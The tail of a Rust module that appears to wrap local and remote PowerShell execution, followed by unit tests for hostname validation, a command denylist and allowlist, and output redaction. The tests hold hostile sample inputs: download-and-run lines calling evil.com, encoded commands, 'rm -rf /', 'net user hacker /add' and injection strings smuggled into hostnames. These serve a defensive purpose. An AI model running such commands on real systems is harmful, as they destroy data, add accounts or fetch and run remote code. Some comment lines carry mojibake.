            run_local(cmd, timeout_secs).await
        }
        Some(target) => run_remote(cmd, target, timeout_secs).await,
    }
}

pub async fn ping_host(host: &str) -> Option<u64> {
    if !validate_hostname(host) {
        return None;
    }
    // Native ping via ping.exe -n 1 -w 2000 (no PowerShell dependency)
    let ping_output = std::process::Command::new("ping")
        .args(["-n", "1", "-w", "2000", host])
        .output()
        .ok()?;
    if ping_output.status.success() {
        let stdout = String::from_utf8_lossy(&ping_output.stdout);
        // Parse ping time from "Reply from 192.168.1.1: bytes=32 time=1ms TTL=64"
        if let Some(ms) = stdout.lines().find_map(|line| {
            let line = line.trim();
            if line.contains("time=") {
                if let Some(pos) = line.find("time=") {
                    let rest = &line[pos + 5..];
                    let num_str: String = rest.chars().take_while(|c| c.is_ascii_digit()).collect();
                    return num_str.parse::<u64>().ok().map(|v| v.max(1));
                }
            }
            if line.contains("time<") {
                return Some(1u64); // <1ms
            }
            None
        }) {
            return Some(ms);
        }
        // Reply without time (e.g. localhost) ÃƒÂ¢Ã¢â€šÂ¬Ã¢â‚¬Â return 0
        if stdout.contains("Reply from") {
            return Some(0u64);
        }
    }
    // Fallback: native TcpStream to port 445 with 2s timeout
    use std::net::TcpStream;
    use std::time::Duration;
    let start = std::time::Instant::now();
    let addr = format!("{}:445", host);
    if let Ok(addr_parsed) = addr.parse() {
        if TcpStream::connect_timeout(&addr_parsed, Duration::from_secs(2)).is_ok() {
            let ms = start.elapsed().as_millis() as u64;
            return Some(ms.max(1));
        }
    }
    None
}

pub async fn get_local_hostname() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "LOCALHOST".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    #[allow(dead_code)]

    #[test]
    fn ps_options_explicit_timeout() {
        let opts = PsOptions { target: None, timeout_secs: Some(30), require_allowlist: false };
        assert_eq!(opts.timeout_secs, Some(30));
        assert!(opts.target.is_none());
    }

    #[test]
    fn ps_options_none_fields_allowed() {
        let opts = PsOptions { target: None, timeout_secs: None, require_allowlist: false };
        assert!(opts.target.is_none());
        assert!(opts.timeout_secs.is_none());
    }

    #[test]
    fn ps_options_default_timeout_is_60() {
        let opts = PsOptions::default();
        assert_eq!(opts.timeout_secs, Some(60));
        assert!(opts.target.is_none());
    }

    #[test]
    fn ps_options_with_target() {
        let opts = PsOptions {
            target: Some("REMOTEPC01".to_string()),
            timeout_secs: Some(15),
            require_allowlist: false,
        };
        assert_eq!(opts.target, Some("REMOTEPC01".to_string()));
        assert_eq!(opts.timeout_secs, Some(15));
    }

    #[test]
    fn ps_options_clone_is_independent() {
        let opts = PsOptions { target: Some("HOST-A".to_string()), timeout_secs: Some(45), require_allowlist: false };
        let cloned = opts.clone();
        assert_eq!(cloned.target, opts.target);
        assert_eq!(cloned.timeout_secs, opts.timeout_secs);
    }

    #[test]
    fn ps_result_success_flag_reflects_zero_exit_code() {
        let r = PsResult {
            stdout: "output".to_string(),
            stderr: String::new(),
            exit_code: 0,
            success: true,
            duration_ms: 50,
            command: "echo test".to_string(),
        };
        assert!(r.success);
        assert_eq!(r.exit_code, 0);
    }

    #[test]
    fn ps_result_failure_flag_reflects_nonzero_exit() {
        let r = PsResult {
            stdout: String::new(),
            stderr: "Access denied".to_string(),
            exit_code: 1,
            success: false,
            duration_ms: 10,
            command: "Get-Item C:\\secret".to_string(),
        };
        assert!(!r.success);
        assert_ne!(r.exit_code, 0);
    }

    #[test]
    fn ps_error_fields_are_accessible() {
        let err = PsError {
            message: "Timed out after 30s".to_string(),
            command: "Get-Process".to_string(),
        };
        assert!(err.message.contains("Timed out"));
        assert_eq!(err.command, "Get-Process");
    }

    #[test]
    fn ps_result_clone_is_independent() {
        let r = PsResult {
            stdout: "hello".to_string(),
            stderr: String::new(),
            exit_code: 0,
            success: true,
            duration_ms: 100,
            command: "Write-Host hello".to_string(),
        };
        let cloned = r.clone();
        assert_eq!(cloned.stdout, r.stdout);
        assert_eq!(cloned.exit_code, r.exit_code);
    }

    #[test]
    fn hostname_valid_simple() {
        assert!(validate_hostname("DESKTOP-ABC123"));
    }

    #[test]
    fn hostname_valid_with_dot() {
        assert!(validate_hostname("pc.corp.example.com"));
    }

    #[test]
    fn hostname_valid_with_hyphen_underscore() {
        assert!(validate_hostname("my-pc_01"));
    }

    #[test]
    fn hostname_rejects_empty() {
        assert!(!validate_hostname(""));
    }

    #[test]
    fn hostname_rejects_semicolon() {
        assert!(!validate_hostname("host;badstuff"));
    }

    #[test]
    fn hostname_rejects_single_quote() {
        assert!(!validate_hostname("host' -Command 'malicious"));
    }

    #[test]
    fn hostname_rejects_spaces() {
        assert!(!validate_hostname("host name"));
    }

    #[test]
    fn hostname_rejects_too_long() {
        let long = "a".repeat(254);
        assert!(!validate_hostname(&long));
    }

    #[test]
    fn hostname_accepts_max_length() {
        let exactly_253 = "a".repeat(253);
        assert!(validate_hostname(&exactly_253));
    }

    #[test]
    fn denylist_blocks_invoke_expression() {
        assert!(find_denylist_match("Invoke-Expression $x").is_some());
    }

    #[test]
    fn denylist_blocks_invoke_expression_lowercase() {
        assert!(find_denylist_match("invoke-expression $x").is_some());
    }

    #[test]
    fn denylist_blocks_downloadstring() {
        assert!(find_denylist_match("(New-Object Net.WebClient).DownloadString('http://evil.com')").is_some());
    }

    #[test]
    fn denylist_blocks_encoded_command() {
        assert!(find_denylist_match("powershell -EncodedCommand AABB==").is_some());
    }

    #[test]
    fn denylist_blocks_bits_transfer() {
        assert!(find_denylist_match("Start-BitsTransfer -Source http://evil").is_some());
    }

    #[test]
    fn denylist_blocks_iex_standalone() {
        assert!(find_denylist_match("iex $cmd").is_some());
        assert!(find_denylist_match("& iex $cmd").is_some());
    }

    #[test]
    fn denylist_allows_iex_inside_word() {
        assert!(find_denylist_match("Get-Content index.txt").is_none());
        assert!(find_denylist_match("Select-String -Pattern regex").is_none());
    }

    #[test]
    fn denylist_allows_safe_command() {
        assert!(find_denylist_match("Get-Process -Name notepad").is_none());
        assert!(find_denylist_match("Restart-Service -Name Spooler").is_none());
    }

    fn assert_injection_char_rejected(c: char) {
        let host = format!("host{c}evil");
        assert!(
            !validate_hostname(&host),
            "validate_hostname must reject hostname containing '{c}' (\\u{{{:04x}}})",
            c as u32
        );
    }

    #[test] fn hostname_rejects_pipe() { assert_injection_char_rejected('|'); }
    #[test] fn hostname_rejects_ampersand() { assert_injection_char_rejected('&'); }
    #[test] fn hostname_rejects_greater_than() { assert_injection_char_rejected('>'); }
    #[test] fn hostname_rejects_less_than() { assert_injection_char_rejected('<'); }
    #[test] fn hostname_rejects_backtick() { assert_injection_char_rejected('`'); }
    #[test] fn hostname_rejects_double_quote() { assert_injection_char_rejected('"'); }
    #[test] fn hostname_rejects_dollar_sign() { assert_injection_char_rejected('$'); }
    #[test] fn hostname_rejects_open_paren() { assert_injection_char_rejected('('); }
    #[test] fn hostname_rejects_close_paren() { assert_injection_char_rejected(')'); }
    #[test] fn hostname_rejects_open_brace() { assert_injection_char_rejected('{'); }
    #[test] fn hostname_rejects_close_brace() { assert_injection_char_rejected('}'); }
    #[test] fn hostname_rejects_open_bracket() { assert_injection_char_rejected('['); }
    #[test] fn hostname_rejects_close_bracket() { assert_injection_char_rejected(']'); }
    #[test] fn hostname_rejects_backslash() { assert_injection_char_rejected('\\'); }
    #[test] fn hostname_rejects_newline() { assert_injection_char_rejected('\n'); }
    #[test] fn hostname_rejects_carriage_return() { assert_injection_char_rejected('\r'); }
    #[test] fn hostname_rejects_null_byte() { assert_injection_char_rejected('\0'); }
    #[test] fn hostname_rejects_at_sign() { assert_injection_char_rejected('@'); }
    #[test] fn hostname_rejects_exclamation() { assert_injection_char_rejected('!'); }

    #[test]
    fn hostname_rejects_rm_rf_injection() {
        assert!(!validate_hostname("server;rm -rf /"));
    }
    #[test]
    fn hostname_rejects_ps_env_var_injection() {
        assert!(!validate_hostname("host$env:USERNAME"));
    }
    #[test]
    fn hostname_rejects_ps_subexpression() {
        assert!(!validate_hostname("host$(whoami)"));
    }
    #[test]
    fn hostname_rejects_pipe_chain_to_iex() {
        assert!(!validate_hostname("host|Invoke-Expression payload"));
    }
    #[test]
    fn hostname_rejects_backtick_escape() {
        assert!(!validate_hostname("host`nmalicious"));
    }
    #[test]
    fn hostname_rejects_forward_path_traversal() {
        assert!(!validate_hostname("../etc/passwd"));
    }
    #[test]
    fn hostname_rejects_backslash_path_traversal() {
        assert!(!validate_hostname(r"..\Windows\system32"));
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_semicolon_injection() {
        assert!(ping_host("server;Stop-Computer -Force").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_pipe_injection() {
        assert!(ping_host("host|Invoke-Expression payload").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_ampersand_injection() {
        assert!(ping_host("host&net user hacker /add").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_backtick_injection() {
        assert!(ping_host("host`nmalicious").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_dollar_sign_injection() {
        assert!(ping_host("host$env:USERNAME").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_empty_string() {
        assert!(ping_host("").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_path_traversal() {
        assert!(ping_host("../evil").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_oversized_hostname() {
        let host = "a".repeat(254);
        assert!(ping_host(&host).await.is_none());
    }

    // ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ Q-2: Additional Unit Tests ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬

    #[test]
    fn test_encode_ps_command_roundtrip() {
        let cmd = "Get-Process -Name notepad";
        let encoded = encode_ps_command(cmd);
        assert!(!encoded.is_empty(), "Encoded command should not be empty");
        assert!(encoded.len() > 10, "Encoded command should be substantial");
        // Check it's valid base64
        use base64::Engine;
        use base64::engine::general_purpose::STANDARD;
        let decoded = STANDARD.decode(&encoded).expect("Should be valid base64");
        assert!(decoded.len() > 0, "Decoded should not be empty");
        // Verify roundtrip
        let chars: Vec<u16> = decoded.chunks(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
        let reconstructed = String::from_utf16(&chars).expect("Should be valid UTF-16");
        assert_eq!(reconstructed, cmd, "Roundtrip should preserve original command");
    }

    #[test]
    fn test_sanitize_output_redacts_password() {
        let input = "Running: script.ps1 -Password MySecret123!
Output: access denied for user admin:password=MySecret123!
Connection string: data source=server;user id=sa;password=MySecret!";
        let result = sanitize_output(input);
        assert!(!result.contains("MySecret123!"), "Password should be redacted");
        assert!(!result.contains("MySecret!"), "Password in connection string should be redacted");
        assert!(result.contains("***REDACTED***"), "Should contain redaction marker");
    }

    #[test]
    fn test_truncate_output_at_boundary() {
        // Test under boundary
        let small = "x".repeat(100);
        let (result, truncated) = truncate_output(&small);
        assert!(!truncated, "Small output should not be truncated");
        assert_eq!(result.len(), 100, "Small output should be unchanged");

        // Test over boundary
        let large = "x".repeat(MAX_OUTPUT_SIZE + 1000);
        let (result, truncated) = truncate_output(&large);
        assert!(truncated, "Large output should be truncated");
        assert!(result.len() < large.len(), "Truncated output should be smaller");
        assert!(result.contains("OUTPUT TRUNCATED"), "Should contain truncation message");
    }

    #[test]
    fn test_sanitize_output_redacts_bearer_token() {
        let input = "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.signature";
        let result = sanitize_output(input);
        assert!(!result.contains("eyJhbG"), "JWT token should be redacted");
        assert!(result.contains("***REDACTED***"), "Should contain redaction marker");
    }

    #[test]
    fn test_sanitize_error_message_redacts_ip() {
        let msg = "Connection to 192.168.1.100 failed: timeout";
        let result = sanitize_error_message(msg);
        assert!(!result.contains("192.168.1.100"), "IP should be redacted");
        assert!(result.contains("***IP***"), "Should contain IP redaction marker");
    }

    #[test]
    fn test_sanitize_error_message_redacts_path() {
        let msg = "Failed to access C:\\Users\\admin\\secret.txt: access denied";
        let result = sanitize_error_message(msg);
        assert!(!result.contains("C:\\Users\\admin"), "Path should be redacted");
        assert!(result.contains("***PATH***"), "Should contain PATH redaction marker");
    }

    #[test]
    fn test_hard_output_limit_constant() {
        // Verify HARD_OUTPUT_LIMIT is exactly 10 MB
        assert_eq!(HARD_OUTPUT_LIMIT, 10 * 1_048_576);
        assert!(HARD_OUTPUT_LIMIT > MAX_OUTPUT_SIZE, "Hard limit must exceed truncation threshold");
        assert_eq!(HARD_OUTPUT_LIMIT / MAX_OUTPUT_SIZE, 10, "Hard limit should be 10x soft limit");
    }

    #[test]
    fn test_shell_escape_handles_path_traversal() {
        // Path traversal attempts (P-4)
        assert_eq!(shell_escape_single("../etc/passwd"), "'../etc/passwd'");
        assert_eq!(shell_escape_single(r"..\Windows\system32"), "'..\\Windows\\system32'");
        assert_eq!(shell_escape_single("../../config"), "'../../config'");
    }

    #[test]
    fn test_shell_escape_handles_null_byte() {
        // Null byte injection attempts (P-4)
        assert_eq!(shell_escape_single("safe\0malicious"), "''");
        assert_eq!(shell_escape_single("\0"), "''");
    }

    #[test]
    fn test_shell_escape_handles_single_quotes() {
        // Single quote handling
        assert_eq!(shell_escape_single("it's"), "'it''s'");
        assert_eq!(shell_escape_single("''"), "''''''");
        assert_eq!(shell_escape_single("normal"), "'normal'");
    }

    #[test]
    fn test_shell_escape_handles_oversized_input() {
        // Input exceeding MAX_SHELL_ARG_LEN should be truncated
        let oversized = "x".repeat(MAX_SHELL_ARG_LEN + 100);
        let result = shell_escape_single(&oversized);
        assert!(result.len() < oversized.len() + 4, "Should truncate oversized input");
        assert!(result.starts_with("'"), "Should be wrapped in quotes");
        assert!(result.ends_with("'"), "Should be wrapped in quotes");
    }

    // ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ C-1: Allowlist Tests ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬

    #[test]
    fn allowlist_accepts_get_process() {
        assert!(validate_allowlist("Get-Process -Name notepad").is_ok());
    }

    #[test]
    fn allowlist_accepts_get_service() {
        assert!(validate_allowlist("Get-Service Spooler -EA 0").is_ok());
    }

    #[test]
    fn allowlist_accepts_cim_query() {
        assert!(validate_allowlist("Get-CimInstance Win32_OperatingSystem").is_ok());
    }

    #[test]
    fn allowlist_accepts_variable_json() {
        assert!(validate_allowlist("$result = Get-Process; $result | ConvertTo-Json -Compress").is_ok());
    }

    #[test]
    fn allowlist_accepts_select_object() {
        assert!(validate_allowlist("Get-Process | Select-Object Id,Name,CPU").is_ok());
    }

    #[test]
    fn allowlist_accepts_try_block() {
        assert!(validate_allowlist(r#"try { $ping = New-Object System.Net.NetworkInformation.Ping; $result = $ping.Send('localhost', 2000) } catch { -1 }"#).is_ok());
    }

    #[test]
    fn allowlist_rejects_stop_computer() {
        assert!(validate_allowlist("Stop-Computer -Force").is_err());
    }

    #[test]
    fn allowlist_rejects_restart_computer() {
        assert!(validate_allowlist("Restart-Computer -Force").is_err());
    }

    #[test]
    fn allowlist_rejects_remove_item() {
        assert!(validate_allowlist("Remove-Item C:\\ -Recurse -Force").is_err());
    }

    #[test]
    fn allowlist_rejects_invoke_expression() {
        assert!(validate_allowlist("Invoke-Expression $x").is_err());
    }

    #[test]
    fn allowlist_rejects_iex() {
        assert!(validate_allowlist("iex $cmd").is_err());
    }

    #[test]
    fn allowlist_rejects_download_string() {
        assert!(validate_allowlist("(New-Object Net.WebClient).DownloadString('http://evil.com')").is_err());
    }

    #[test]
    fn allowlist_rejects_start_process() {
        assert!(validate_allowlist("Start-Process powershell -ArgumentList '-NoProfile -Command iex'").is_err());
    }

    #[test]
    fn allowlist_rejects_encoded_command() {
        assert!(validate_allowlist("powershell -EncodedCommand AABB==").is_err());
    }

    #[test]
    fn allowlist_accepts_ps_drive_query() {
        assert!(validate_allowlist("Get-PSDrive C -ErrorAction SilentlyContinue | Select-Object Name,Used,Free").is_ok());
    }

    #[test]
    fn allowlist_accepts_win_event_query() {
        assert!(validate_allowlist("Get-WinEvent -LogName System -MaxEvents 100 -EA 0 | Select-Object TimeCreated, Id").is_ok());
    }

    #[test]
    fn allowlist_accepts_net_adapter_query() {
        assert!(validate_allowlist("Get-NetAdapter | Where-Object Status -eq Up | Select-Object Name,Status").is_ok());
    }

    #[test]
    fn run_ps_requires_allowlist_rejects_iam_kill() {
        // This should fail when require_allowlist is true
        let rt = tokio::runtime::Runtime::new().unwrap();
        let result = rt.block_on(async {
            let opts = PsOptions {
                target: None,
                timeout_secs: Some(5),
                require_allowlist: true,
            };
            run_ps("Stop-Process -Name explorer -Force", opts).await
        });
        assert!(result.is_err(), "run_ps with require_allowlist=true should reject Stop-Process");
        let err = result.unwrap_err();
        assert!(err.message.contains("allowlist"), "Error should mention allowlist");
    }

    #[test]
    fn run_ps_allowlist_still_blocks_denylist() {
        // Denylist should still work even without allowlist
        let rt = tokio::runtime::Runtime::new().unwrap();
        let result = rt.block_on(async {
            let opts = PsOptions {
                target: None,
                timeout_secs: Some(5),
                require_allowlist: false,
            };
            run_ps("Invoke-Expression $x", opts).await
        });
        assert!(result.is_err(), "run_ps should still block denylist patterns");
        let err = result.unwrap_err();
        assert!(err.message.contains("disallowed"), "Error should mention disallowed pattern");
    }

    #[test]
    fn ps_options_default_does_not_require_allowlist() {
        let opts = PsOptions::default();
        assert!(!opts.require_allowlist, "Default should not require allowlist for backward compat");
    }

    #[test]
    fn ps_options_explicit_allowlist_true() {
        let opts = PsOptions {
            target: None,
            timeout_secs: Some(30),
            require_allowlist: true,
        };
        assert!(opts.require_allowlist);
    }
}
